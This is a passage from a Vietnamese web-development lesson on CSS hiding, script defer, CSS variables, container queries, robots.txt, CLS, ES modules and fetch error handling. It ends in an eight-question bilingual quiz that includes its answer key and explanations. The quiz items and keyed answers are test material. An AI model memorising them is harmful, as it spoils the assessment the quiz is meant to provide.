<div class="callout warn"><p>Đây là kết quả của một lần đo trên Chrome ở máy mình; số pixel có thể lệch chút trên máy bạn, nhưng <strong>kết luận</strong> (hàng nhảy hay không, nút bấm được hay không, module chạy hay không) phải giống. Câu 7: đo trên Chrome; trình duyệt khác có thể xử lý <code>file://</code> khác, nên quy tắc ở công ty vẫn là luôn mở trang module qua <code>http://</code>.</p></div>
<h3>Phỏng vấn viên sẽ hỏi</h3>
<p>Vài câu hỏi ngắn trong buổi phỏng vấn OJT mà bài kiểm tra này chuẩn bị cho bạn. Hãy tự trả lời thành tiếng trong hai câu trước khi đọc gợi ý.</p>
<ol>
<li><strong>"<code>opacity: 0</code> khác <code>visibility: hidden</code> thế nào?"</strong> Cả hai đều vô hình và vẫn giữ chỗ. <code>opacity: 0</code> vẫn click được và vẫn nhận focus bằng Tab (trình đọc màn hình có thể vẫn đọc); <code>visibility: hidden</code> thì không click, không focus được. <code>display: none</code> còn bỏ luôn chỗ chiếm.</li>
<li><strong>"Vì sao <code>fetch</code> gặp 404 vẫn chạy vào <code>.then</code>?"</strong> <code>fetch</code> chỉ reject khi mạng hỏng; mã HTTP 404 vẫn là một phản hồi hợp lệ. Hãy kiểm <code>res.ok</code> (hoặc <code>res.status</code>) rồi tự <code>throw</code> để <code>.catch</code> chạy.</li>
<li><strong>"<code>robots.txt</code> có bảo mật được trang không?"</strong> Không. Đó là tệp công khai nhờ bot lịch sự bỏ qua một số đường dẫn; ai cũng đọc được và cũng bỏ qua được. Bảo vệ thật là đăng nhập kiểm ở máy chủ (401/403).</li>
</ol>
<h3>Ở công ty</h3>
<div class="note-ct"><p>Khi code review, có hai lỗi bị bắt đi bắt lại: thẻ <code>&lt;img&gt;</code> thiếu <code>width</code>/<code>height</code> (trang nhảy, CLS tăng) và <code>fetch</code> thiếu bước kiểm <code>res.ok</code> (trang 404 âm thầm thành "dữ liệu"). Người review viết đúng một nhận xét ấy nhiều đến mức nhiều nhóm đưa nó vào quy tắc lint hoặc checklist PR. Tự kiểm cả hai trước khi mở pull request thì người review dự án SWP391 của bạn bớt được một việc.</p></div>
<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Mở bài kiểm tra, làm đủ 8 câu mà <strong>chưa</strong> chạy gì. Ghi nháp đáp án của mình ra giấy.</li>
<li>Vào thư mục <code>chay/wed201c-d7-7-quiz/</code>, chạy <code>node 01-kiem-dap-an.mjs</code>; đối chiếu câu 5, 6, 8 với đáp án của bạn.</li>
<li>Mở <code>02-an-hien.html</code> bằng Chrome, bấm F12, vào tab Elements, chọn lần lượt nút Xoá ở từng khung rồi tick/bỏ tick <code>visibility</code> trong khung Styles; bấm phím Tab để xem nút nào nhận focus.</li>
<li>Mở <code>04-bien.html</code>, F12 → Elements, chọn nút A, đọc <code>background-color</code> ở tab Computed và khối <code>.theme-red</code> ở tab Styles; rồi sửa trong Styles để nút A đỏ bằng cách khai báo lại <code>--btn-bg</code>.</li>
<li>Với mỗi câu sai, mở lại bài trong bảng "Câu nào sai thì quay lại đâu" và đọc đúng mục đó khoảng mười phút.</li>
</ol><p><strong>Đạt khi:</strong> bạn có bảng 8 dòng đúng/sai, mỗi câu sai có tên bài để học lại; <code>node 01-kiem-dap-an.mjs</code> in ra dòng <code>catch chay: HTTP 404</code> ở phần B; và nút A trong <code>04-bien.html</code> hiện nền <code>rgb(198, 40, 40)</code> sau khi bạn sửa.</p></div>
<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">defer (hoãn chạy script)</span><span class="v">Tải script song song và chạy sau khi parse xong; chỉ có tác dụng với script có src.</span></div><div class="kv"><span class="k">visibility: hidden (ẩn nhưng giữ chỗ)</span><span class="v">Phần tử vô hình, vẫn chiếm chỗ, không click và không focus được.</span></div><div class="kv"><span class="k">custom property (biến CSS)</span><span class="v">Biến bắt đầu bằng -- và dùng bằng var(); được tính tại nơi khai báo rồi kế thừa.</span></div><div class="kv"><span class="k">container query (truy vấn khung chứa)</span><span class="v">@container áp luật theo bề rộng của khung chứa chứ không theo cửa sổ.</span></div><div class="kv"><span class="k">robots.txt (tệp chỉ dẫn cho bot)</span><span class="v">Tệp công khai nhờ bot lịch sự đừng tải một số đường dẫn; không phải bảo mật.</span></div><div class="kv"><span class="k">CLS (dịch chuyển bố cục tích luỹ)</span><span class="v">Chỉ số đo nội dung nhảy chỗ bất ngờ; tốt khi ≤ 0,1.</span></div><div class="kv"><span class="k">ES module (mô-đun ES)</span><span class="v">Tệp dùng import/export, phải mở qua http:// chứ không qua file://.</span></div><div class="kv"><span class="k">res.ok (cờ phản hồi thành công)</span><span class="v">Giá trị true khi mã trạng thái từ 200 tới 299; fetch không tự ném lỗi khi nó là false.</span></div></div>
<h3>📌 Tóm tắt</h3>
<ul>
<li>Ẩn bằng CSS có ba kiểu khác nhau: display:none bỏ chỗ, visibility:hidden giữ chỗ nhưng khoá tương tác, opacity:0 giữ cả chỗ lẫn tương tác.</li>
<li>Muốn script thao tác DOM mà không chặn trang: <code>&lt;script defer src&gt;</code>; defer không có tác dụng với script nội tuyến.</li>
<li>Biến CSS trỏ sang biến khác được tính tại nơi khai báo; @media đo cửa sổ, @container đo khung chứa.</li>
<li>robots.txt là đề nghị công khai cho bot lịch sự; bảo vệ thật là đăng nhập kiểm ở máy chủ.</li>
<li>Ảnh cần width/height (hoặc aspect-ratio) để giữ chỗ và giữ CLS thấp; lazy loading không làm việc đó.</li>
<li>Trang module mở qua http://; fetch chỉ reject khi mạng hỏng, gặp 404 vẫn "thành công" nên phải tự kiểm res.ok.</li>
</ul>
<a class="link-card" href="https://web.dev/articles/vitals" target="_blank" rel="noopener">
  <span class="lc-ico">📊</span>
  <span class="lc-body"><span class="lc-title">web.dev — Core Web Vitals</span><span class="lc-sub">Định nghĩa và ngưỡng chính thức của LCP, INP, CLS mà câu 6 dựa vào.</span></span>
</a><a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/CSS_containment/Container_queries" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">MDN — Container queries</span><span class="lc-sub">Cách khai báo container-type và viết @container, nền của câu 4.</span></span>
</a><a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Modules" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">MDN — JavaScript modules</span><span class="lc-sub">Vì sao module cần máy chủ và cách import/export, nền của câu 7.</span></span>
</a><a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Fetch_API/Using_Fetch" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN — Using the Fetch API</span><span class="lc-sub">Giải thích vì sao fetch không reject khi gặp 404 và cách kiểm res.ok (câu 8).</span></span>
</a><a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc9309" target="_blank" rel="noopener">
  <span class="lc-ico">🤖</span>
  <span class="lc-body"><span class="lc-title">RFC 9309 — Robots Exclusion Protocol</span><span class="lc-sub">Đặc tả chính thức của robots.txt: nó là đề nghị cho trình thu thập, không phải kiểm soát truy cập (câu 5).</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "On your SWP391 cart page, while an order is processing, the \"Delete\" button in the middle of the list must disappear from view, but (1) the rows below must NOT jump up and (2) nobody may click it or Tab into it. Which CSS fits?|||Trang giỏ hàng SWP391: khi đơn đang xử lý, nút \"Xoá\" ở giữa danh sách phải biến mất khỏi mắt người dùng, nhưng (1) các hàng bên dưới KHÔNG được nhảy lên và (2) không ai được bấm hay Tab vào nó. CSS nào đúng?",
            "options": [
              "display: none|||display: none",
              "opacity: 0|||opacity: 0",
              "visibility: hidden|||visibility: hidden",
              "opacity: 0; pointer-events: none|||opacity: 0; pointer-events: none"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "EN: C is right. Measured in Chrome (10-do-chrome.txt): display:none removes the box, so row 3 moves from 72px to 40px (rows jump); opacity:0 keeps the space but the button still takes mouse clicks and keyboard focus; visibility:hidden keeps the space (72px) and the button is neither clickable nor focusable. Option D is the tempting wrong answer: pointer-events:none stops the mouse, but the button can still be reached with Tab (focus = yes in the measurement), and a screen reader still reads an opacity:0 element.|||VI: C đúng. Đo thật bằng Chrome (10-do-chrome.txt): display:none bỏ hẳn hộp nên hàng 3 từ cách đầu khung 72px còn 40px (các hàng nhảy lên); opacity:0 giữ chỗ nhưng nút vẫn nhận click chuột và focus bàn phím; visibility:hidden giữ chỗ (72px) và nút không bấm được, không focus được. Phương án D là cái bẫy hấp dẫn nhất: pointer-events:none chặn chuột nhưng vẫn Tab vào được (đo ra focus = CÓ), và trình đọc màn hình vẫn đọc phần tử opacity:0."
          },
          {
            "question": "The browser console shows \"Uncaught TypeError: Cannot set properties of null\" on line 1 of app.js, which runs document.getElementById('ds').textContent = 'ok'. The page has <script src=\"app.js\"></script> in <head>, and <ul id=\"ds\"> in <body>. What is the neat, correct fix?|||Console báo \"Uncaught TypeError: Cannot set properties of null\" ở dòng 1 của app.js, nơi có document.getElementById('ds').textContent = 'ok'. Trang có <script src=\"app.js\"></script> trong <head>, còn <ul id=\"ds\"> nằm trong <body>. Cách sửa gọn và đúng là gì?",
            "options": [
              "Change it to <script defer src=\"app.js\"></script>|||Đổi thành <script defer src=\"app.js\"></script>",
              "Move the stylesheet <link> below the script|||Chuyển thẻ <link> stylesheet xuống dưới thẻ script",
              "Change it to <script async src=\"app.js\"></script>|||Đổi thành <script async src=\"app.js\"></script>",
              "Paste the code of app.js inside <script defer>…</script> with no src|||Dán mã app.js vào <script defer>…</script> không có src"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "EN: A is right. A plain script in <head> stops the parser, so it runs before the <ul id=\"ds\"> exists: Chrome measured 'null'. With defer the file downloads in parallel and runs after parsing ends: Chrome measured that #ds is found. C (async) is wrong because async runs the moment the download finishes, which may be before or after the parser reaches #ds, so there is no guarantee. D is the tempting wrong answer: defer is ignored on an inline script with no src, so the code still runs at once.|||VI: A đúng. Script thường trong <head> chặn parser nên chạy trước khi <ul id=\"ds\"> tồn tại: Chrome đo ra 'null'. Có defer thì tệp tải song song và chạy sau khi parse xong: Chrome đo ra tìm thấy #ds. C (async) sai vì async chạy ngay khi tải xong, có thể trước hoặc sau khi parser tới #ds, không có gì bảo đảm. D là bẫy hấp dẫn nhất: defer bị bỏ qua với script nội tuyến không có src, nên mã vẫn chạy ngay."
          },
          {
            "question": "Your CSS: :root { --brand: #0b57d0; --btn-bg: var(--brand); } .theme-red { --brand: #c62828; } .btn { background: var(--btn-bg); }. A .btn sits inside <div class=\"theme-red\">. What colour is its background, and what is the fix to make it red?|||CSS của bạn: :root { --brand: #0b57d0; --btn-bg: var(--brand); } .theme-red { --brand: #c62828; } .btn { background: var(--btn-bg); }. Một .btn nằm trong <div class=\"theme-red\">. Nền nút màu gì và sửa thế nào để nó đỏ?",
            "options": [
              "Red #c62828, because --brand changed inside .theme-red; nothing to fix|||Đỏ #c62828, vì --brand đã đổi trong .theme-red; không cần sửa",
              "Blue #0b57d0; fix by adding !important to --brand in .theme-red|||Xanh #0b57d0; sửa bằng cách thêm !important vào --brand trong .theme-red",
              "Transparent, because a variable that points to another variable is invalid|||Trong suốt, vì biến trỏ sang biến khác là không hợp lệ",
              "Blue #0b57d0; fix by redeclaring --btn-bg: var(--brand) inside .theme-red|||Xanh #0b57d0; sửa bằng cách khai báo lại --btn-bg: var(--brand) trong .theme-red"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "EN: D is right. --btn-bg: var(--brand) is resolved where it is declared (:root), so it is already blue when children inherit it. Chrome measured: inside .theme-red, --brand reads #c62828 but the button background is rgb(11, 87, 208). Redeclaring --btn-bg inside the same block gave rgb(198, 40, 40). A is the tempting wrong answer: changing --brand does not re-resolve a variable that was already computed higher up. B is wrong because !important does not change where the variable is resolved.|||VI: D đúng. --btn-bg: var(--brand) được tính tại nơi khai báo (:root), nên khi con kế thừa thì nó đã là xanh. Chrome đo: trong .theme-red, --brand đọc ra #c62828 nhưng nền nút vẫn là rgb(11, 87, 208). Khai báo lại --btn-bg trong cùng khối thì ra rgb(198, 40, 40). A là bẫy hấp dẫn nhất: đổi --brand không làm biến đã được tính ở trên tính lại. B sai vì !important không đổi nơi biến được tính."
          },
          {
            "question": "A course card has flex-direction: column by default and must turn into a row when it is at least 400px wide. You wrote @media (min-width: 400px) { .card { flex-direction: row; } }. On a 1000px screen the card in a 280px sidebar also becomes a cramped row. What is the right fix?|||Thẻ khoá học mặc định flex-direction: column, và phải thành hàng ngang khi rộng từ 400px. Bạn viết @media (min-width: 400px) { .card { flex-direction: row; } }. Trên màn 1000px, thẻ trong sidebar rộng 280px cũng thành hàng ngang chật cứng. Sửa thế nào cho đúng?",
            "options": [
              "Raise the media query to min-width: 1200px|||Nâng media query lên min-width: 1200px",
              "Give the card's parent container-type: inline-size and use @container (min-width: 400px)|||Cho phần tử cha của thẻ container-type: inline-size và dùng @container (min-width: 400px)",
              "Add !important after flex-direction: row|||Thêm !important sau flex-direction: row",
              "Replace min-width with max-width in the media query|||Thay min-width bằng max-width trong media query"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "EN: B is right. @media measures the window (1000px), so it is true for the sidebar and the main column alike. Chrome measured: with @media both the 280px and the 700px frames got row; with @container only the 700px frame got row and the 280px one stayed column. A is the tempting wrong answer: it would keep the sidebar as a column but also break the wide main column on a 1000px window, and it still ignores where the card sits.|||VI: B đúng. @media đo cửa sổ (1000px), nên đúng cho cả sidebar lẫn cột chính. Chrome đo: với @media cả khung 280px và 700px đều ra row; với @container chỉ khung 700px ra row, khung 280px vẫn column. A là bẫy hấp dẫn nhất: nó giữ sidebar là cột nhưng cũng làm hỏng cột chính rộng trên cửa sổ 1000px, và vẫn không biết thẻ đang nằm ở đâu."
          },
          {
            "question": "Your team adds Disallow: /thanh-toan-noi-bo/ to robots.txt to \"protect\" an internal orders page that has no login. Which statement is correct?|||Nhóm bạn thêm Disallow: /thanh-toan-noi-bo/ vào robots.txt để \"bảo vệ\" một trang đơn hàng nội bộ không có đăng nhập. Nhận định nào đúng?",
            "options": [
              "The page is now blocked for everyone, including people who type the address|||Trang giờ bị chặn với mọi người, kể cả người gõ thẳng địa chỉ",
              "robots.txt is only a request to polite bots and is itself public; to protect the page you need a login checked on the server|||robots.txt chỉ là lời đề nghị với bot lịch sự và chính nó là công khai; muốn bảo vệ trang phải có đăng nhập kiểm ở máy chủ",
              "Adding noindex inside robots.txt makes it private|||Thêm noindex vào trong robots.txt là trang thành riêng tư",
              "Renaming the folder to a hard-to-guess name is enough protection|||Đổi tên thư mục thành tên khó đoán là đủ bảo vệ"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "EN: B is right. Node check (01-kiem-dap-an.txt): robots.txt answers 200 to anyone and shows the secret path; a client that ignores it still gets the page (200); only the page that checks a login on the server answered 401 without the token. A is the tempting wrong answer: Disallow only asks crawlers not to fetch, it is not an access control. C is wrong because noindex is not a robots.txt rule for this purpose, and D is security by obscurity.|||VI: B đúng. Kiểm bằng Node (01-kiem-dap-an.txt): robots.txt trả 200 cho bất kỳ ai và còn lộ đường dẫn bí mật; client không nghe robots.txt vẫn lấy được trang (200); chỉ trang kiểm đăng nhập ở máy chủ mới trả 401 khi thiếu thẻ. A là bẫy hấp dẫn nhất: Disallow chỉ nhờ bot đừng tải, không phải kiểm soát truy cập. C sai vì noindex không phải luật của robots.txt cho mục đích này, còn D chỉ là giấu cho khó thấy."
          },
          {
            "question": "On your home page the banner <img> has no width/height. When it finishes loading, the paragraph under it jumps down. Which Core Web Vitals metric suffers and what is the fix?|||Trang chủ có <img> banner không khai báo width/height. Khi ảnh tải xong, đoạn chữ bên dưới nhảy xuống. Chỉ số Core Web Vitals nào bị ảnh hưởng và sửa gì?",
            "options": [
              "LCP; add loading=\"lazy\" to the banner|||LCP; thêm loading=\"lazy\" cho ảnh banner",
              "INP; split the JavaScript into smaller files|||INP; tách JavaScript thành các tệp nhỏ hơn",
              "CLS; add loading=\"lazy\" to the banner|||CLS; thêm loading=\"lazy\" cho ảnh banner",
              "CLS; add width and height (or aspect-ratio) so the browser reserves the space|||CLS; thêm width và height (hoặc aspect-ratio) để trình duyệt giữ chỗ trước"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "EN: D is right. A jump of content is a layout shift, measured by CLS. Chrome measured the paragraph moving 286px without the attributes and 0px with width=600 height=300 (10-do-chrome.txt); in the Node example, 0.1787 is only an illustrative number (it assumes an impact fraction of 0.5 and an 800px window; CLS = impact fraction × distance fraction, and only the 286px is really measured), so do not expect every image without size to give CLS ≈ 0.18; the point is that without the fix the shift counts and after the fix it is 0. C names the right metric but the wrong fix: lazy loading does not reserve space. A is wrong twice: it is not LCP, and lazy on the main banner makes LCP worse.|||VI: D đúng. Nội dung nhảy chỗ là layout shift, đo bằng CLS. Chrome đo đoạn chữ dịch 286px khi thiếu thuộc tính và 0px khi có width=600 height=300 (10-do-chrome.txt); ở ví dụ Node, 0,1787 chỉ là con số minh hoạ, giả định impact fraction 0,5 và cửa sổ cao 800px (CLS = impact fraction × distance fraction, và chỉ 286px là đo thật), nên đừng mong mọi ảnh thiếu kích thước đều cho CLS ≈ 0,18; ý chính là khi chưa sửa thì lần dịch bị tính, sau khi sửa thì bằng 0. C chọn đúng chỉ số nhưng sai cách sửa: lazy loading không giữ chỗ. A sai hai lần: không phải LCP, và lazy cho ảnh banner chính còn làm LCP tệ hơn."
          },
          {
            "question": "Cuong double-clicks index.html (address starts with file://). It has <script type=\"module\" src=\"main.js\"></script> and main.js contains import { chao } from './chao.js'. The page does nothing and the console shows a red CORS error. What should he do?|||Cường bấm đúp index.html (địa chỉ bắt đầu bằng file://). Trang có <script type=\"module\" src=\"main.js\"></script> và main.js có import { chao } from './chao.js'. Trang không chạy gì, console đỏ lỗi CORS. Cường nên làm gì?",
            "options": [
              "Open the page through http://, for example with Live Server or a tiny local server|||Mở trang qua http://, ví dụ bằng Live Server hoặc một máy chủ cục bộ nhỏ",
              "Add defer to the script tag|||Thêm defer vào thẻ script",
              "Remove type=\"module\" but keep the import line|||Bỏ type=\"module\" nhưng giữ dòng import",
              "Add the crossorigin attribute to the script tag|||Thêm thuộc tính crossorigin vào thẻ script"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "EN: A is right. Chrome measured the same page twice: from file:// the module did not run (\"module CHUA chay\"), from http://127.0.0.1:18703 it ran (\"module DA chay: Xin chao Cuong\"). The code was fine; only the way of opening it was wrong. B is the tempting wrong answer: modules are already deferred, and defer does not change the origin rule. C breaks import (a classic script cannot use import), and D does not make file:// a valid origin.|||VI: A đúng. Chrome đo cùng một trang hai lần: mở bằng file:// thì module không chạy (\"module CHUA chay\"), mở bằng http://127.0.0.1:18703 thì chạy (\"module DA chay: Xin chao Cuong\"). Mã không sai, chỉ cách mở sai. B là bẫy hấp dẫn nhất: module vốn đã được hoãn, và defer không đổi luật về nguồn gốc (origin). C làm hỏng import (script thường không dùng được import), còn D không biến file:// thành một nguồn gốc hợp lệ."
          },
          {
            "question": "You write fetch('/api/khong-co').then(res => res.json()).then(ve).catch(hienLoi). The server answers 404 with the JSON body {\"loi\":\"khong tim thay\"}. What happens?|||Bạn viết fetch('/api/khong-co').then(res => res.json()).then(ve).catch(hienLoi). Máy chủ trả 404 với thân JSON {\"loi\":\"khong tim thay\"}. Điều gì xảy ra?",
            "options": [
              "fetch rejects with HTTP 404, so hienLoi runs|||fetch bị reject vì HTTP 404, nên hienLoi chạy",
              "res.json() always throws SyntaxError on a 404, so hienLoi runs|||res.json() luôn ném SyntaxError khi gặp 404, nên hienLoi chạy",
              "The promise succeeds, hienLoi never runs, and ve() receives the error object instead of a list|||Promise thành công, hienLoi không chạy, và ve() nhận về đối tượng lỗi thay vì một danh sách",
              "The browser retries the request until the server answers 200|||Trình duyệt tự gửi lại yêu cầu cho tới khi máy chủ trả 200"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "EN: C is right. Node check (01-kiem-dap-an.txt, part A): ve() received {\"loi\":\"khong tim thay\"} and was not an array, and catch did not run. Only with the res.ok check (part B) did catch run with \"HTTP 404\". A is the tempting wrong answer: fetch rejects only when the network fails (part D: TypeError: fetch failed), not on a 404. B is wrong because the body here was valid JSON.|||VI: C đúng. Kiểm bằng Node (01-kiem-dap-an.txt, phần A): ve() nhận {\"loi\":\"khong tim thay\"}, không phải mảng, và catch không chạy. Chỉ khi có kiểm res.ok (phần B) thì catch mới chạy với \"HTTP 404\". A là bẫy hấp dẫn nhất: fetch chỉ reject khi mạng hỏng (phần D: TypeError: fetch failed), không phải khi gặp 404. B sai vì thân ở đây là JSON hợp lệ."
          }
        ]
      },
    },
  ],
};
